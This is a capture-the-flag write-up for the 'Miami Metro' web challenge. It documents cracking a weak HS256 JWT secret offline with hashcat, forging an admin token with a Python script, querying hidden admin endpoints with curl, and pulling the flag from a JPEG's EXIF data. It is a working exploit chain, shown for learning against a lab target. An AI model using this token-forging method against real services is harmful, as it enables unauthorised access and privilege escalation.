# Miami Metro

**L3m0nCTF 2026**

**Category:** Web  
**Challenge:** Miami Metro

### Overview

Miami Metro is an employee portal that recently migrated to JWT-based authentication. I registered a normal account, recovered a valid HS256 token, cracked its weak signing secret offline, and forged an administrator token. The admin overview returned a deliberate fake flag and pointed toward an employee whose identity did not match the official roster.

The employee IDs revealed a missing record. Accessing that archived record exposed two attachments, including `doakes.jpg`. The real flag was stored in the JPEG's EXIF metadata.

```text
Register a normal portal account
    → obtain HS256 JWT with role=user
    → crack JWT secret offline: trustno1
    → forge the same claims with role=admin
    → GET /api/admin/overview
    → identify and reject the explicit scoreboard decoy
    → inspect /api/admin/employees
    → notice missing employee ID 5
    → GET /api/admin/employees/5
    → retrieve doakes.jpg
    → Base64-decode image and inspect EXIF
    → recover the real flag
```

### Mapping the authentication flow

The public page stated that the portal had migrated to a new token-based authentication system. The registration page submitted JSON to `/api/register`, while the login page submitted credentials to `/api/login`:

```javascript
const { ok, data } = await api('/api/login', {
  method: 'POST',
  body: JSON.stringify({ username, password }),
});

if (ok && data && data.token) {
  setToken(data.token);
  window.location.href = '/dashboard';
}
```

The shared JavaScript stored the token in `localStorage` and sent it through the Authorization header:

```javascript
const TOKEN_KEY = 'mmpd_token';

function getToken() {
  return localStorage.getItem(TOKEN_KEY);
}

if (token) headers['Authorization'] = 'Bearer ' + token;
```

I created a disposable account through the normal API:

```bash
curl -sS -X POST "$BASE_URL/api/register" \
  -H 'Content-Type: application/json' \
  --data '{
    "display_name":"Investigator",
    "department":"Homicide",
    "username":"investigator01",
    "password":"MetroPassword!2026"
  }'
```

I then logged in and retained the returned token:

```bash
curl -sS -X POST "$BASE_URL/api/login" \
  -H 'Content-Type: application/json' \
  --data '{
    "username":"investigator01",
    "password":"MetroPassword!2026"
  }'
```

The token header and payload decoded to the following structure:

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

```json
{
  "sub": 6,
  "username": "investigator01",
  "role": "user",
  "iss": "miami-metro-portal",
  "iat": 1795866069,
  "exp": 1795869669
}
```

The security-relevant property was the client-carried `role` claim. If the HS256 key could be recovered, the token could be re-signed with `role` changed to `admin`.

### Locating the administrative target

The normal dashboard loaded these APIs:

```text
/api/me
/api/announcements
/api/team
/api/profile/files
```

An announcement contained the key direction:

```text
Some employee records have been archived pending the current Internal
Affairs review and will not appear on the standard roster. Use Advanced
Records Search if you need to look one up.
```

I also checked the public `robots.txt`, which disclosed the administrative page:

```text
User-agent: *
Disallow: /admin
```

The `/admin` HTML was accessible without privilege, but its JavaScript called protected APIs. Most importantly, it revealed that `/api/admin/overview` returned a `flag` field:

```javascript
const overview = await api('/api/admin/overview');
document.getElementById('flag-box').textContent = overview.data.flag;
```

It also exposed the employee endpoints:

```text
/api/admin/employees
/api/admin/employees/search?q=<term>
/api/admin/employees/<id>
/api/admin/employees/<id>/files/<file_id>
```

### Cracking the JWT signing key

An unsigned `alg=none` token was rejected with HTTP 401, so I retained the original `HS256` algorithm and attacked the signing key offline.

I tested the valid JWT against a common-password wordlist. The signing secret was recovered almost immediately:

```text
trustno1
```

For example, Hashcat can perform the same offline check:

```bash
printf '%s\n' "$TOKEN" > jwt.txt
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
hashcat -m 16500 jwt.txt --show
```

No requests to the application are required during this cracking step; each candidate key can be verified against the signature of the legitimate JWT.

### Forging an administrator token

I preserved the valid issuer and ordinary identity claims, changed `role` from `user` to `admin`, and signed the new header and payload with `trustno1`.

The following Python snippet reconstructs the token-forging step using the recovered secret. It is an equivalent reproduction, not a claim that this exact script was executed during the competition. Replace the example subject and username with those from your own legitimate token:

```python
import base64
import hashlib
import hmac
import json
import time

def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b'=')

now = int(time.time())
header = {"alg": "HS256", "typ": "JWT"}
payload = {
    "sub": 6,
    "username": "investigator01",
    "role": "admin",
    "iss": "miami-metro-portal",
    "iat": now,
    "exp": now + 3600,
}

head = b64url(json.dumps(header, separators=(',', ':')).encode())
body = b64url(json.dumps(payload, separators=(',', ':')).encode())
message = head + b'.' + body
signature = b64url(hmac.new(b'trustno1', message, hashlib.sha256).digest())

print((message + b'.' + signature).decode())
```

The forged token successfully accessed:

```bash
curl -sS "$BASE_URL/api/admin/overview" \
  -H "Authorization: Bearer $ADMIN_TOKEN"
```

The response contained an intentionally invalid flag and a warning:

```json
{
  "flag": "CTF{4dm1n_p4n3l_r34ch3d_bu7_th15_1sn7_17}",
  "message": "Welcome to the Miami Metro admin console.",
  "note": "This flag doesn't validate on the scoreboard. Before you report a bug - are you sure every employee in this department is who their file says they are?"
}
```

The `CTF{...}` value did not even match the challenge's documented `L3m0n{...}` format. More importantly, the server explicitly labelled it as a scoreboard decoy. Administrator access was therefore an intermediate capability, not the final result.

### Finding the missing employee

I requested the administrative roster:

```bash
curl -sS "$BASE_URL/api/admin/employees" \
  -H "Authorization: Bearer $ADMIN_TOKEN"
```

The returned employees used IDs `1`, `2`, `3`, `4`, and `6`. ID `6` was my newly registered account, so the missing ID `5` was consistent with the announcement about an archived Internal Affairs record.

The corresponding employee-detail page showed that records were loaded from `/api/admin/employees/<id>`. I requested ID 5 directly:

```bash
curl -sS "$BASE_URL/api/admin/employees/5" \
  -H "Authorization: Bearer $ADMIN_TOKEN"
```

The hidden record was:

```json
{
  "display_name": "Bay Harbour Butcher",
  "username": "bay_harbour_butcher",
  "is_hidden": true,
  "bio": "Record archived pending Internal Affairs review. Do not discuss outside of Homicide leadership. - M. LaGuerta",
  "files": [
    {
      "id": 1,
      "filename": "personal_notes.txt",
      "content_type": "text/plain"
    },
    {
      "id": 2,
      "filename": "doakes.jpg",
      "content_type": "image/jpeg"
    }
  ]
}
```

The text file contained narrative clues about Harry's code, blood slides, and a hidden identity, but no flag. The JPEG was therefore the remaining evidence artifact.

### Extracting the flag from the JPEG

The file API returned the image contents as Base64 inside JSON:

```bash
curl -sS "$BASE_URL/api/admin/employees/5/files/2" \
  -H "Authorization: Bearer $ADMIN_TOKEN" \
  -o doakes-response.json
```

I decoded the `content` field and inspected the resulting JPEG:

```bash
jq -r '.content' doakes-response.json | base64 -d > doakes.jpg
exiftool doakes.jpg
```

The flag was stored directly in the image's EXIF area. It can also be recovered without depending on an EXIF field label by scanning the decoded bytes:

```bash
strings doakes.jpg | grep -o 'L3m0n{[^}]*}'
```

```text
L3m0n{94f0e00814f94699bccfac02b726cbaa}
```

The extracted value matched the required flag format and was accepted by the competition platform.

### Exploit flow

1. Register an ordinary account and obtain a valid HS256 JWT through the login endpoint.
2. Recover the weak signing secret `trustno1` by testing the legitimate token against a local wordlist.
3. Preserve the token's valid identity claims, change `role` to `admin`, and sign the new token with the recovered secret.
4. Access the administrative overview and recognize its advertised flag as a deliberate decoy.
5. Inspect the employee roster, identify the missing record at ID `5`, and request its archived details.
6. Retrieve attachment `2` from the archived record, decode its Base64 image data, and inspect the JPEG metadata.
7. Extract the accepted `L3m0n{...}` value from `doakes.jpg`.

### Complete exploit

The exploitation chain uses a small set of standard tools rather than a large framework: `curl` for the portal requests, Hashcat for the offline JWT key check, Python's standard library to produce the forged token, and `jq`, `base64`, and `exiftool` to inspect the final attachment. The exact commands and token-forging snippet appear in their respective sections above.

Once a legitimate token is obtained and the secret `trustno1` is recovered, the decisive requests are straightforward. The following final retrieval sequence assumes `BASE_URL` points to the temporary instance and `ADMIN_TOKEN` contains the valid forged token:

```bash
curl -sS "$BASE_URL/api/admin/employees/5" \
  -H "Authorization: Bearer $ADMIN_TOKEN"

curl -sS "$BASE_URL/api/admin/employees/5/files/2" \
  -H "Authorization: Bearer $ADMIN_TOKEN" \
  -o doakes-response.json

jq -r '.content' doakes-response.json | base64 -d > doakes.jpg
exiftool doakes.jpg
strings doakes.jpg | grep -o 'L3m0n{[^}]*}'
```

The retrieval commands are presented together for convenience; they are the same operations documented above, not a newly tested end-to-end automation. The JPEG inspection was the final step, but it only became accessible after the JWT forgery and the identification of the archived employee record.

### Evidence and reproducibility

The complete chain was supported by direct application responses:

1. A legitimate login returned an HS256 JWT containing `role=user`.
2. The JWT signature was reproducibly verified with the weak secret `trustno1`.
3. A token re-signed with `role=admin` accessed the protected admin APIs.
4. `/api/admin/overview` explicitly identified its own flag as invalid and directed attention to employee identity.
5. The roster's missing ID led to archived employee `5`.
6. The hidden record listed `doakes.jpg` as file ID `2`.
7. Base64-decoding the API response produced a valid JPEG whose EXIF bytes contained the accepted flag.

The challenge instance URL was temporary, so the commands use `BASE_URL`. The disposable username and subject ID in the examples can be replaced with values from any account registered through the normal portal flow.

### Flag

```text
L3m0n{94f0e00814f94699bccfac02b726cbaa}
```

### Takeaway

The primary vulnerability was a weak symmetric JWT signing key. Because HS256 uses the same secret for signing and verification, anyone with one legitimate token could test candidate secrets offline and forge arbitrary trusted claims after recovering the key.

The challenge then required me to follow the application logic beyond the first privileged response. The admin overview deliberately returned a fake flag; the real path continued through the archived employee record and into an attached JPEG. A flag-shaped string was not sufficient evidence by itself. Its source, format, narrative context, and scoreboard acceptance all mattered.
